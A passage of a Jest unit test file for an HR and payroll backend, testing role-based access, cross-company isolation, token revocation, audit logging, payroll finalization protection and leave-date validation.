    const statusMock = jest.fn().mockReturnValue({ json: jsonMock });
    const hostMock: any = {
      switchToHttp: () => ({
        getResponse: () => ({ status: statusMock }),
        getRequest: () => ({ url: '/api/employees/123' }),
      }),
    };
    filter.catch(new Error('Invalid prisma.user.findUnique() invocation'), hostMock);
    expect(statusMock).toHaveBeenCalledWith(500);
    expect(jsonMock).toHaveBeenCalledWith(
      expect.objectContaining({ message: 'Internal server error' }),
    );
    expect(jsonMock.mock.calls[0][0].requestId).toBeTruthy();
  });

  // Bug #1 & Bug #2 & Bug #6: HR role enforcement on attendance reports, validated bulk DTO, & cross-company account creation lock
  it('#9 locks attendance inout/daily/monthly to HR roles and blocks cross-company bulkCreate onboarding', async () => {
    for (const method of ['getInOutReport', 'getDailyReport', 'getMonthlyReport'] as const) {
      const roles = Reflect.getMetadata(ROLES_KEY, (AttendanceController.prototype as any)[method]);
      expect(roles).toEqual(['SUPER_ADMIN', 'HR_ADMIN', 'HR_MANAGER']);
    }

    // Service-level defense-in-depth: plain EMPLOYEE calling getDailyReport is restricted to their own employeeId
    const attFindMany = jest.fn().mockResolvedValue([]);
    const attSvc = new AttendanceService({ employee: { findMany: attFindMany } } as any);
    await attSvc.getDailyReport('2026-12-22', {
      id: 'u-emp-1',
      employeeId: 'emp-1',
      companyId: 'comp-1',
      roles: ['EMPLOYEE'],
    } as any);
    expect(attFindMany).toHaveBeenCalledWith(
      expect.objectContaining({
        where: expect.objectContaining({ id: 'emp-1', companyId: 'comp-1' }),
      }),
    );

    // BulkCreateEmployeesDto rejects malformed nested items
    const badBulkDto = plainToInstance(BulkCreateEmployeesDto, {
      employees: [{ employeeCode: '', firstName: 'A', lastName: 'B', email: 'not-an-email' }],
    });
    const bulkErrors = await validate(badBulkDto);
    expect(bulkErrors.length).toBeGreaterThan(0);

    // Non-super-admin HR passing forged dto.companyId = 'comp-other' is rejected on create & stripped to user.companyId in bulkCreate
    const empSvc = new EmployeesService({
      employee: { findFirst: jest.fn().mockResolvedValue(null), findUnique: jest.fn().mockResolvedValue(null) },
    } as any);
    const hrCaller: any = { id: 'hr-1', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };
    await expect(
      empSvc.create(
        { employeeCode: 'C2', firstName: 'X', lastName: 'Y', email: 'x@comp2.com', joiningDate: '2026-12-22', companyId: 'comp-2' } as any,
        hrCaller,
      ),
    ).rejects.toThrow(ForbiddenException);

    const createSpy = jest.spyOn(empSvc, 'create').mockResolvedValue({ id: 'new-1' } as any);
    try {
      await empSvc.bulkCreate(
        [{ employeeCode: 'C3', firstName: 'X', lastName: 'Y', email: 'x3@co.com', joiningDate: '2026-12-22', companyId: 'comp-2' } as any],
        hrCaller,
      );
      expect(createSpy).toHaveBeenCalledWith(
        expect.objectContaining({ companyId: 'comp-1' }),
        hrCaller,
      );
    } finally {
      createSpy.mockRestore();
    }
  });

  // Bug #3 & Bug #5: Suspended company blocks login/JWT/refresh, and deactivated user revokes tokens & blocks refresh
  it('#10 enforces active Company.status and User.status across login, JWT validate, refreshToken, and deactivate', async () => {
    const passHash = await require('bcrypt').hash('StrongPass123!', 4);
    const suspendedCompany = { id: 'comp-susp', status: 'SUSPENDED' };

    const findFirstUser = jest.fn().mockResolvedValue({
      id: 'u-1',
      email: 'u@susp.com',
      passwordHash: passHash,
      status: 'ACTIVE',
      isSuperAdmin: false,
      companyId: 'comp-susp',
      company: suspendedCompany,
      roles: [],
    });
    const authSvc = new AuthService({ user: { findFirst: findFirstUser } } as any, {} as any, {} as any);
    await expect(
      authSvc.login({ identifier: 'u@susp.com', password: 'StrongPass123!' }, '10.0.0.5'),
    ).rejects.toThrow(ForbiddenException);

    // JwtStrategy rejects suspended company for regular user, allows SUPER_ADMIN
    const jwtFindUnique = jest.fn().mockResolvedValue({
      id: 'u-1',
      email: 'u@susp.com',
      status: 'ACTIVE',
      isSuperAdmin: false,
      companyId: 'comp-susp',
      company: suspendedCompany,
      employee: null,
      roles: [],
    });
    const strategy = new JwtStrategy(
      { getOrThrow: () => 'test-secret-with-enough-length-32chars' } as any,
      { user: { findUnique: jwtFindUnique } } as any,
    );
    await expect(
      strategy.validate({ sub: 'u-1', email: 'u@susp.com', roles: ['EMPLOYEE'], permissions: [], isSuperAdmin: false }),
    ).rejects.toThrow(UnauthorizedException);

    // refreshToken rejects inactive users & suspended companies
    const refreshFindUnique = jest.fn().mockResolvedValue({
      id: 'rt-1',
      isRevoked: false,
      expiresAt: new Date(Date.now() + 60000),
      user: {
        id: 'u-1',
        status: 'INACTIVE',
        isSuperAdmin: false,
        company: { id: 'comp-1', status: 'ACTIVE' },
        roles: [],
      },
    });
    const authRefreshSvc = new AuthService(
      { refreshToken: { findUnique: refreshFindUnique } } as any,
      {} as any,
      {} as any,
    );
    await expect(
      authRefreshSvc.refreshToken({ refreshToken: 'raw-token' }),
    ).rejects.toThrow(UnauthorizedException);

    // deactivate syncs user.status = INACTIVE and revokes refreshTokens
    const deactPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          userId: 'u-1',
          companyId: 'comp-1',
          employmentStatus: 'FULL_TIME',
          user: { isSuperAdmin: false, status: 'ACTIVE', roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
        update: jest.fn().mockResolvedValue({ id: 'emp-1', employmentStatus: 'TERMINATED' }),
      },
      user: { update: jest.fn().mockResolvedValue({ id: 'u-1', status: 'INACTIVE' }) },
      refreshToken: { updateMany: jest.fn().mockResolvedValue({ count: 2 }) },
      $transaction: jest.fn(async (cb: any) => cb(deactPrisma)),
    };
    const empSvc = new EmployeesService(deactPrisma);
    await empSvc.deactivate('emp-1', {
      id: 'hr-1',
      companyId: 'comp-1',
      isSuperAdmin: false,
      roles: ['HR_ADMIN'],
    } as any);
    expect(deactPrisma.user.update).toHaveBeenCalledWith({
      where: { id: 'u-1' },
      data: { status: 'INACTIVE' },
    });
    expect(deactPrisma.refreshToken.updateMany).toHaveBeenCalledWith({
      where: { userId: 'u-1', isRevoked: false },
      data: { isRevoked: true },
    });
  });

  // Bug #4 & Bug #7: deletePermanently audit trail + finalized payroll protection, and non-negative payroll DTO amounts
  it('#11 blocks deleting employee with finalized payroll, audits permanent deletes, and rejects negative payroll amounts', async () => {
    const finalizedPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          userId: 'u-1',
          companyId: 'comp-1',
          employeeCode: 'E001',
          firstName: 'A',
          lastName: 'B',
          email: 'a@b.com',
          user: { isSuperAdmin: false, roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
      },
      payrollRecord: { count: jest.fn().mockResolvedValue(1) },
    };
    const empSvcFinal = new EmployeesService(finalizedPrisma);
    await expect(
      empSvcFinal.deletePermanently('emp-1', { id: 'hr-1', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any),
    ).rejects.toThrow(BadRequestException);

    // Unfinalized employee deletion creates AuditLog entry before cascade delete
    const cleanPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-2',
          userId: 'u-2',
          companyId: 'comp-1',
          employeeCode: 'E002',
          firstName: 'C',
          lastName: 'D',
          email: 'c@d.com',
          user: { isSuperAdmin: false, roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
        delete: jest.fn().mockResolvedValue({ id: 'emp-2' }),
      },
      payrollRecord: { count: jest.fn().mockResolvedValue(0), deleteMany: jest.fn() },
      attendanceEvent: { deleteMany: jest.fn() },
      attendanceRecord: { deleteMany: jest.fn() },
      leaveBalance: { deleteMany: jest.fn() },
      leaveApplication: { deleteMany: jest.fn() },
      salaryStructure: { deleteMany: jest.fn() },
      userRole: { deleteMany: jest.fn() },
      refreshToken: { deleteMany: jest.fn() },
      user: { delete: jest.fn() },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-del-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(cleanPrisma)),
    };
    const empSvcClean = new EmployeesService(cleanPrisma);
    await empSvcClean.deletePermanently('emp-2', { id: 'hr-1', email: 'hr@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any);
    expect(cleanPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({ action: 'EMPLOYEE_PERMANENTLY_DELETED', entityId: 'emp-2' }),
      }),
    );

    // Negative salary / deduction amounts rejected by DTO validation
    const negSalaryDto = plainToInstance(CreateSalaryStructureDto, {
      employeeId: 'emp-1',
      basicSalary: -5000,
      hra: 1000,
      conveyance: 0,
      specialAllowance: 0,
      epfEmployee: -100,
      professionalTax: 0,
    });
    const salaryErrors = await validate(negSalaryDto);
    expect(salaryErrors.length).toBeGreaterThanOrEqual(2);

    const negOverrideDto = plainToInstance(OverridePayrollItemDto, {
      recordId: 'rec-1',
      netSalary: -1,
      reason: 'Invalid negative net',
    });
    const overrideErrors = await validate(negOverrideDto);
    expect(overrideErrors.length).toBeGreaterThan(0);
  });

  // New Audit #1, #2, #4 + HR-only circular/announcement/birthday delete
  it('#12 restricts notifications/feed/thought and offices/assign-me to HR, supports deleting circulars/feed/thought, and protects SUSPENDED logins on reactivation', async () => {
    // 1) Controller @Roles checks on notifications & circulars & offices/assign-me
    for (const method of ['postFeed', 'deleteFeedItem', 'saveThought', 'deleteThought'] as const) {
      const roles = Reflect.getMetadata(ROLES_KEY, (NotificationsController.prototype as any)[method]);
      expect(roles).toEqual(['SUPER_ADMIN', 'HR_ADMIN', 'HR_MANAGER']);
    }
    expect(Reflect.getMetadata(ROLES_KEY, CircularsController.prototype.remove)).toEqual([
      'SUPER_ADMIN',
      'HR_ADMIN',
      'HR_MANAGER',
    ]);
    expect(Reflect.getMetadata(ROLES_KEY, OfficesController.prototype.assignMe)).toEqual([
      'SUPER_ADMIN',
      'HR_ADMIN',
      'HR_MANAGER',
    ]);

    // Service-level role rejection for plain EMPLOYEE
    const notifSvc = new NotificationsService({} as any);
    const plainEmp: any = { id: 'u-emp', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };
    await expect(
      notifSvc.postFeed({ type: 'alert', title: 'Phish', message: 'Click here' }, plainEmp),
    ).rejects.toThrow(ForbiddenException);
    await expect(
      notifSvc.saveThought({ thought: 'Hack', date: '2026-12-22' }, plainEmp),
    ).rejects.toThrow(ForbiddenException);

    const officeSvc = new OfficesService({} as any);
    await expect(officeSvc.assignEmployees('off-1', [], plainEmp)).rejects.toThrow(ForbiddenException);

    // 2) Length limits on CreateFeedDto & SaveThoughtDto
    const hugeFeed = plainToInstance(CreateFeedDto, {
      type: 'announcement',
      title: 'A'.repeat(200),
      message: 'B'.repeat(2100),
    });
    expect((await validate(hugeFeed)).length).toBeGreaterThanOrEqual(2);
    const hugeThought = plainToInstance(SaveThoughtDto, { thought: 'T'.repeat(600) });
    expect((await validate(hugeThought)).length).toBeGreaterThan(0);

    // 3) HR deleteFeedItem deletes entire broadcast group & deleteThought clears company setting
    const createdAt = new Date('2026-12-22T09:00:00Z');
    const delNotifPrisma: any = {
      notification: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'n-1',
          companyId: 'comp-1',
          title: 'Happy Birthday! 🎂',
          message: 'Wishing Priya a happy birthday!',
          referenceId: 'feed:birthday',
          createdAt,
        }),
        deleteMany: jest.fn().mockResolvedValue({ count: 5 }),
      },
      applicationSetting: { deleteMany: jest.fn().mockResolvedValue({ count: 1 }) },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(delNotifPrisma)),
    };
    const delNotifSvc = new NotificationsService(delNotifPrisma);
    const hrCaller: any = { id: 'hr-1', email: 'hr@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_ADMIN'] };
    const feedDelRes = await delNotifSvc.deleteFeedItem('n-1', hrCaller);
    expect(feedDelRes.deletedCount).toBe(5);
    expect(delNotifPrisma.notification.deleteMany).toHaveBeenCalledWith(
      expect.objectContaining({
        where: expect.objectContaining({ companyId: 'comp-1', referenceId: 'feed:birthday' }),
      }),
    );

    const thoughtDelRes = await delNotifSvc.deleteThought(hrCaller);
    expect(thoughtDelRes.deletedCount).toBe(1);

    // Cross-company circular delete blocked; same-company succeeds & deletes notifications
    const circPrisma: any = {
      circular: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'circ-1',
          title: 'Policy',
          targetCompanies: [{ companyId: 'comp-1' }],
        }),
        delete: jest.fn().mockResolvedValue({ id: 'circ-1' }),
      },
      notification: { deleteMany: jest.fn().mockResolvedValue({ count: 3 }) },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-2' }) },
      $transaction: jest.fn(async (cb: any) => cb(circPrisma)),
    };
    const circSvc = new CircularsService(circPrisma);
    await expect(
      circSvc.remove('circ-1', { id: 'hr-2', companyId: 'comp-2', isSuperAdmin: false, roles: ['HR_ADMIN'] } as any),
    ).rejects.toThrow(ForbiddenException);
    const circDelRes = await circSvc.remove('circ-1', hrCaller);
    expect(circDelRes.deletedId).toBe('circ-1');
    expect(circPrisma.notification.deleteMany).toHaveBeenCalled();

    // 4) Reactivating a TERMINATED employee does NOT override a SUSPENDED login account
    const suspPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-s',
          userId: 'u-s',
          companyId: 'comp-1',
          employmentStatus: 'TERMINATED',
          user: { status: 'SUSPENDED', isSuperAdmin: false, roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
        update: jest.fn().mockResolvedValue({ id: 'emp-s', employmentStatus: 'FULL_TIME' }),
      },
      user: { update: jest.fn() },
      auditLog: { findFirst: jest.fn(), create: jest.fn() },
      $transaction: jest.fn(async (cb: any) => cb(suspPrisma)),
    };
    const empSvcSusp = new EmployeesService(suspPrisma);
    await empSvcSusp.deactivate('emp-s', hrCaller);
    expect(suspPrisma.user.update).not.toHaveBeenCalled();
  });

  // #13 Finalized payroll protection, leave half-day/pending-balance/range caps, bulk approval, and UTC date parsing
  it('#13 blocks finalized payroll overwrites, restricts half-day/range/pending balance, uses bulk attendance approval, and parses dates in UTC', async () => {
    const hrCaller: any = { id: 'hr-1', email: 'hr@co.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };

    // 1) bulkUploadPayroll rejects FINALIZED period without mutating records/salaryStructure
    const finalizedPeriodPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue({ id: 'pp-1', companyId: 'comp-1', status: 'FINALIZED' }),
        upsert: jest.fn(),
      },
      salaryStructure: { updateMany: jest.fn(), create: jest.fn() },
      auditLog: { create: jest.fn() },
    };
    const payrollSvc1 = new PayrollService(finalizedPeriodPrisma);
    await expect(
      payrollSvc1.bulkUploadPayroll(
        {
          year: 2026,
          month: 10,
          records: [{ employeeCode: 'EMP001', basicSalary: 1 }] as any,
        },
        hrCaller,
      ),
    ).rejects.toThrow(ConflictException);
    expect(finalizedPeriodPrisma.payrollPeriod.upsert).not.toHaveBeenCalled();
    expect(finalizedPeriodPrisma.salaryStructure.updateMany).not.toHaveBeenCalled();

    // 1b) bulkUploadPayroll rejects when target employee already has a FINALIZED record, and logs audit on valid upload
    const finalizedRecPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue({ id: 'pp-2', companyId: 'comp-1', status: 'PROCESSING' }),
        upsert: jest.fn().mockResolvedValue({ id: 'pp-2', companyId: 'comp-1', status: 'PROCESSING' }),
      },
      payrollRecord: {
        findMany: jest.fn().mockResolvedValue([{ id: 'pr-1', employee: { employeeCode: 'EMP001' } }]),
      },
    };
    await expect(
      new PayrollService(finalizedRecPrisma).bulkUploadPayroll(
        { year: 2026, month: 10, records: [{ employeeCode: 'EMP001', basicSalary: 100 }] as any },
        hrCaller,
      ),
    ).rejects.toThrow(ConflictException);

    const editableBulkPrisma: any = {
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue(null),
        upsert: jest.fn().mockResolvedValue({ id: 'pp-3', companyId: 'comp-1', status: 'PROCESSING' }),
      },
      payrollRecord: {
        findMany: jest.fn().mockResolvedValue([]),
        findFirst: jest.fn().mockResolvedValue(null),
        upsert: jest.fn().mockResolvedValue({ id: 'pr-new' }),
      },
      employee: { findFirst: jest.fn().mockResolvedValue({ id: 'emp-1', companyId: 'comp-1', employeeCode: 'EMP001' }) },
      salaryStructure: { updateMany: jest.fn().mockResolvedValue({ count: 1 }), create: jest.fn().mockResolvedValue({ id: 'ss-1' }) },
      payrollLineItem: { deleteMany: jest.fn(), createMany: jest.fn() },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-bulk' }) },
      $transaction: jest.fn(async (cb: any) => cb(editableBulkPrisma)),
    };
    await new PayrollService(editableBulkPrisma).bulkUploadPayroll(
      { year: 2026, month: 10, records: [{ employeeCode: 'EMP001', basicSalary: 50000 }] as any },
      hrCaller,
    );
    expect(editableBulkPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({ action: 'PAYROLL_BULK_UPLOAD', entityId: 'pp-3' }),
      }),
    );

    // 2) generateIndividualPayslip rejects overwriting a FINALIZED record
    const indivPrisma: any = {
      employee: { findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', companyId: 'comp-1', employeeCode: 'EMP001' }) },
      payrollPeriod: {
        findUnique: jest.fn().mockResolvedValue({ id: 'pp-4', companyId: 'comp-1', status: 'PROCESSING' }),
        upsert: jest.fn().mockResolvedValue({ id: 'pp-4', companyId: 'comp-1', status: 'PROCESSING' }),
      },
      payrollRecord: {
        findFirst: jest.fn().mockResolvedValue({ id: 'pr-fin', status: 'FINALIZED' }),
        upsert: jest.fn(),
      },
      $transaction: jest.fn(async (cb: any) => cb(indivPrisma)),
    };
    await expect(
      new PayrollService(indivPrisma).generateIndividualPayslip(
        { employeeId: 'emp-1', year: 2026, month: 10, basicSalary: 2 } as any,
        hrCaller,
      ),
    ).rejects.toThrow(ConflictException);
    expect(indivPrisma.payrollRecord.upsert).not.toHaveBeenCalled();

    // 3) Half-day multi-day leave & unbounded range rejected by DTO and LeaveService
    const badHalfDayDto = plainToInstance(ApplyLeaveDto, {
      leaveTypeId: 'lt-1',
      startDate: '2027-03-01',
      endDate: '2027-03-30',
      isHalfDay: true,
      reason: 'Vacation',
    });
    expect((await validate(badHalfDayDto)).length).toBeGreaterThan(0);

    const longRangeDto = plainToInstance(ApplyLeaveDto, {
      leaveTypeId: 'lt-1',
      startDate: '2027-01-01',
      endDate: '2060-12-31',
      isHalfDay: false,
      reason: 'Too long',
    });
    expect((await validate(longRangeDto)).length).toBeGreaterThan(0);

    // Pending balance is reserved atomically and cannot be double-spent across pending requests
    const empCaller: any = { id: 'u-1', employeeId: 'emp-1', companyId: 'comp-1', roles: ['EMPLOYEE'] };
    const leaveApplyPrisma: any = {
      employee: { findUnique: jest.fn().mockResolvedValue({ id: 'emp-1', gender: 'MALE', companyId: 'comp-1' }) },
      leaveType: { findUnique: jest.fn().mockResolvedValue({ id: 'lt-1', code: 'EL', name: 'Earned Leave', annualEntitlement: 10 }) },
      leaveApplication: { findFirst: jest.fn().mockResolvedValue(null), create: jest.fn() },
      leaveBalance: {
        findUnique: jest.fn().mockResolvedValue({ id: 'lb-1', availableDays: 5, pendingDays: 4 }),
      },
      $transaction: jest.fn(async (cb: any) => cb(leaveApplyPrisma)),
    };
    const leaveSvc = new LeaveService(leaveApplyPrisma);
    expect(() =>
      leaveSvc.calculateLeaveDuration(parseDateOnlyUtc('2027-03-01'), parseDateOnlyUtc('2027-03-30'), 'EL', true),
    ).toThrow(BadRequestException);

    await expect(
      leaveSvc.applyLeave(
        {
          leaveTypeId: 'lt-1',
          startDate: '2027-04-05',
          endDate: '2027-04-06',
          reason: 'Two days when only 1 unreserved remains',
        },
        empCaller,
      ),
    ).rejects.toThrow(BadRequestException);
    expect(leaveApplyPrisma.leaveApplication.create).not.toHaveBeenCalled();

    // 4) reviewLeave uses bulk findMany + createMany/updateMany instead of per-day upsert
    const reviewPrisma: any = {
      leaveApplication: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'la-bulk',
          companyId: 'comp-1',
          employeeId: 'emp-1',
          leaveTypeId: 'lt-1',
          status: 'PENDING',
          startDate: new Date('2027-03-01T00:00:00.000Z'),
          endDate: new Date('2027-03-03T00:00:00.000Z'),
          totalDays: 3,
          employee: { id: 'emp-1', userId: 'u-1', firstName: 'A', lastName: 'B' },
          leaveType: { name: 'EL' },
        }),
        updateMany: jest.fn().mockResolvedValue({ count: 1 }),
      },
      leaveBalance: { findUnique: jest.fn().mockResolvedValue(null) },
      attendanceRecord: {
        findMany: jest.fn().mockResolvedValue([{ id: 'att-1', date: new Date('2027-03-01T00:00:00.000Z') }]),
        updateMany: jest.fn().mockResolvedValue({ count: 1 }),
        createMany: jest.fn().mockResolvedValue({ count: 2 }),
        upsert: jest.fn(),
      },
      notification: { create: jest.fn().mockResolvedValue({ id: 'n-1' }) },
      $transaction: jest.fn(async (cb: any) => cb(reviewPrisma)),
    };
    await new LeaveService(reviewPrisma).reviewLeave('la-bulk', { status: 'APPROVED' as any }, hrCaller);
    expect(reviewPrisma.attendanceRecord.upsert).not.toHaveBeenCalled();
    expect(reviewPrisma.attendanceRecord.updateMany).toHaveBeenCalledTimes(1);
    expect(reviewPrisma.attendanceRecord.createMany).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.arrayContaining([
          expect.objectContaining({ date: new Date('2027-03-02T00:00:00.000Z') }),
          expect.objectContaining({ date: new Date('2027-03-03T00:00:00.000Z') }),
        ]),
      }),
    );

    // 5) Date-only strings parse to exact UTC midnight (never shifted by server timezone)
    expect(parseDateOnlyUtc('2027-03-01').toISOString()).toBe('2027-03-01T00:00:00.000Z');
  });

  // #14 Cross-company employee FK check, termination user sync, JWT passwordChangedAt/reset, circular stats/publish, and office geofence history
  it('#14 rejects cross-company employee FKs, syncs TERMINATED status on update, invalidates pre-reset/change JWTs, scopes circular stats, publishes default circulars, and soft-deletes offices', async () => {
    const hrCaller: any = { id: 'hr-1', email: 'hr@comp1.com', companyId: 'comp-1', isSuperAdmin: false, roles: ['HR_MANAGER'] };

    // 1) Employee update blocks cross-company reportingManagerId / officeLocationId
    const empFkPrisma: any = {
      employee: {
        findUnique: jest.fn(async ({ where }: any) => {
          if (where?.id === 'emp-1') {
            return { id: 'emp-1', userId: 'u-1', companyId: 'comp-1', employeeCode: 'E1', employmentStatus: 'FULL_TIME', workLocationType: 'ON_SITE' };
          }
          if (where?.id === 'mgr-other') {
            return { id: 'mgr-other', companyId: 'comp-2' };
          }
          return null;
        }),
        update: jest.fn(),
      },
      officeLocation: {
        findUnique: jest.fn(async () => ({ id: 'off-other', companyId: 'comp-2' })),
      },
      $transaction: jest.fn(async (cb: any) => cb(empFkPrisma)),
    };
    const empSvcFk = new EmployeesService(empFkPrisma);
    await expect(
      empSvcFk.update('emp-1', { reportingManagerId: 'mgr-other' } as any, hrCaller),
    ).rejects.toThrow(ForbiddenException);
    await expect(
      empSvcFk.update('emp-1', { officeLocationId: 'off-other' } as any, hrCaller),
    ).rejects.toThrow(ForbiddenException);
    expect(empFkPrisma.employee.update).not.toHaveBeenCalled();

    // 2) Setting employmentStatus=TERMINATED through update deactivates user, revokes refresh tokens, and audits
    const termPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-1',
          userId: 'u-1',
          companyId: 'comp-1',
          employeeCode: 'E1',
          employmentStatus: 'FULL_TIME',
          workLocationType: 'ON_SITE',
          user: { status: 'ACTIVE', isSuperAdmin: false, roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
        update: jest.fn().mockResolvedValue({ id: 'emp-1', employmentStatus: 'TERMINATED' }),
      },
      user: { update: jest.fn().mockResolvedValue({ id: 'u-1', status: 'INACTIVE' }) },
      refreshToken: { updateMany: jest.fn().mockResolvedValue({ count: 2 }) },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-t' }) },
      $transaction: jest.fn(async (cb: any) => cb(termPrisma)),
    };
    await new EmployeesService(termPrisma).update('emp-1', { employmentStatus: 'TERMINATED' as any }, hrCaller);
    expect(termPrisma.user.update).toHaveBeenCalledWith({
      where: { id: 'u-1' },
      data: { status: 'INACTIVE' },
    });
    expect(termPrisma.refreshToken.updateMany).toHaveBeenCalledWith({
      where: { userId: 'u-1', isRevoked: false },
      data: { isRevoked: true },
    });
    expect(termPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({ action: 'EMPLOYEE_DEACTIVATED', entityId: 'emp-1' }),
      }),
    );

    // 3) & 5) Circular create without status defaults to PUBLISHED + notifies, and getStats scopes to caller company
    const circPrisma: any = {
      company: { findMany: jest.fn().mockResolvedValue([{ id: 'comp-1', code: 'C1' }]) },
      circular: {
        create: jest.fn(async ({ data }: any) => ({ id: 'circ-new', ...data })),
        findUnique: jest.fn().mockResolvedValue({
          id: 'circ-shared',
          title: 'Shared Policy',
          targetCompanies: [{ companyId: 'comp-1' }, { companyId: 'comp-2' }],
          acknowledgements: [
            { id: 'a-1', employee: { id: 'e-1', companyId: 'comp-1', firstName: 'A', lastName: 'One', employeeCode: 'C1-1' } },
            { id: 'a-2', employee: { id: 'e-2', companyId: 'comp-2', firstName: 'B', lastName: 'Two', employeeCode: 'C2-1' } },
          ],
        }),
      },
      circularTargetCompany: { create: jest.fn() },
      employee: {
        findMany: jest.fn().mockResolvedValue([{ userId: 'u-1', companyId: 'comp-1' }]),
        count: jest.fn().mockResolvedValue(2),
      },
      notification: { create: jest.fn() },
      $transaction: jest.fn(async (cb: any) => cb(circPrisma)),
    };
    const circSvc = new CircularsService(circPrisma);
    const createdCirc: any = await circSvc.create(
      { title: 'Notice', content: 'Hello', targetCompanyCodes: ['C1'] } as any,
      hrCaller,
    );
    expect(createdCirc.status).toBe('PUBLISHED');
    expect(createdCirc.publishedAt).toBeInstanceOf(Date);
    expect(circPrisma.notification.create).toHaveBeenCalledTimes(1);

    const stats = await circSvc.getStats('circ-shared', hrCaller);
    expect(circPrisma.employee.count).toHaveBeenCalledWith({
      where: { companyId: { in: ['comp-1'] } },
    });
    expect(stats.acknowledgements).toHaveLength(1);
    expect(stats.acknowledgements[0].employee.employeeCode).toBe('C1-1');

    // 4) JwtStrategy rejects terminated employee, pre-passwordChangedAt tokens, and pre-reset tokens; resetPassword logs audit
    const cfgMock: any = { getOrThrow: jest.fn().mockReturnValue('test-secret-0123456789abcdef0123456789') };
    const resetAuditAt = new Date('2026-12-22T10:00:00.000Z');
    const jwtPrisma: any = {
      user: {
        findUnique: jest.fn()
          .mockResolvedValueOnce({
            id: 'u-term',
            email: 't@c.com',
            status: 'ACTIVE',
            isSuperAdmin: false,
            companyId: 'comp-1',
            passwordChangedAt: null,
            company: { code: 'C1', status: 'ACTIVE' },
            employee: { id: 'e-term', employmentStatus: 'TERMINATED' },
            roles: [],
          })
          .mockResolvedValueOnce({
            id: 'u-chg',
            email: 'c@c.com',
            status: 'ACTIVE',
            isSuperAdmin: false,
            companyId: 'comp-1',
            passwordChangedAt: resetAuditAt,
            company: { code: 'C1', status: 'ACTIVE' },
            employee: { id: 'e-chg', employmentStatus: 'FULL_TIME' },
            roles: [],
          })
          .mockResolvedValueOnce({
            id: 'u-rst',
            email: 'r@c.com',
            status: 'ACTIVE',
            isSuperAdmin: false,
            companyId: 'comp-1',
            passwordChangedAt: null,
            company: { code: 'C1', status: 'ACTIVE' },
            employee: { id: 'e-rst', employmentStatus: 'FULL_TIME' },
            roles: [],
          }),
      },
      auditLog: {
        findFirst: jest.fn().mockResolvedValue({ createdAt: resetAuditAt }),
      },
    };
    const jwtStrat = new JwtStrategy(cfgMock, jwtPrisma);
    await expect(
      jwtStrat.validate({ sub: 'u-term', email: 't@c.com', roles: [], permissions: [], isSuperAdmin: false }),
    ).rejects.toThrow(UnauthorizedException);
    await expect(
      jwtStrat.validate({
        sub: 'u-chg',
        email: 'c@c.com',
        roles: [],
        permissions: [],
        isSuperAdmin: false,
        authTime: resetAuditAt.getTime() - 1000,
      }),
    ).rejects.toThrow(UnauthorizedException);
    await expect(
      jwtStrat.validate({
        sub: 'u-rst',
        email: 'r@c.com',
        roles: [],
        permissions: [],
        isSuperAdmin: false,
        authTime: resetAuditAt.getTime() - 1000,
      }),
    ).rejects.toThrow(UnauthorizedException);

    // resetPassword writes EMPLOYEE_PASSWORD_RESET audit entry
    const resetPwdPrisma: any = {
      employee: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'emp-r',
          userId: 'u-r',
          companyId: 'comp-1',
          employeeCode: 'E-R',
          user: { id: 'u-r', isSuperAdmin: false, roles: [{ role: { name: 'EMPLOYEE' } }] },
        }),
      },
      user: { update: jest.fn().mockResolvedValue({ id: 'u-r' }) },
      refreshToken: { updateMany: jest.fn().mockResolvedValue({ count: 1 }) },
      auditLog: { create: jest.fn().mockResolvedValue({ id: 'aud-r' }) },
      $transaction: jest.fn(async (cb: any) => cb(resetPwdPrisma)),
    };
    await new EmployeesService(resetPwdPrisma).resetPassword('emp-r', hrCaller);
    expect(resetPwdPrisma.auditLog.create).toHaveBeenCalledWith(
      expect.objectContaining({
        data: expect.objectContaining({ action: 'EMPLOYEE_PASSWORD_RESET', entityId: 'u-r' }),
      }),
    );

    // 6) Deleting an office soft-deletes (isActive=false) and preserves geofenceAuditLog
    const officePrisma: any = {
      officeLocation: {
        findUnique: jest.fn().mockResolvedValue({
          id: 'off-1',
          companyId: 'comp-1',
          name: 'HQ',
          code: 'HQ',
          address: 'Main',
          latitude: 17.7,
          longitude: 83.3,
          radiusMeters: 100,
